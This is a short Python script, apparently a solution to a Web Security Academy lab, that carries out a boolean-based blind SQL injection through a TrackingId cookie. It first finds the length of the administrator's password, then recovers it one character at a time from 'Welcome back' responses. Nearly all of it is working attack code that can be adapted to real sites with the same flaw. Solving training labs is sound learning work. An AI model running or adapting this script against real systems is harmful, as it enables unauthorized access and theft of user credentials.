import requests

url = "https://0af600e203790a66804fd5b300b100ac.web-security-academy.net/filter?category=Pets"

pass_size = 0

password = ""

ok = False

letters = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"

cookies = {
    "TrackingId": "iEUOzR14ClzOoZug' AND '1'='1",
    "session": "ed0navxcpBcQT9KtNmGZyRNx0HCEH3qK"
}

def get_pass_size():
    while True:
        global pass_size
        pass_size += 1
        cookies["TrackingId"] = f"iEUOzR14ClzOoZug' AND LENGTH((SELECT password FROM users WHERE username='administrator'))={pass_size}--"
        response = requests.get(url, cookies=cookies)
        if "Welcome back" in response.text:
            ok = True
            break
    return ok


if (get_pass_size()):
    for i in range(pass_size):
        for letter in letters:
            cookies["TrackingId"] = f"iEUOzR14ClzOoZug' AND (SELECT SUBSTRING(password,{i+1},1) FROM users WHERE username='administrator')='{letter}'--"
            response = requests.get(url, cookies=cookies)
            if "Welcome back" in response.text:
                password += letter
                print(f"Found letter {i+1}: {letter}")
                break

print(f"Password for administrator is: {password}")
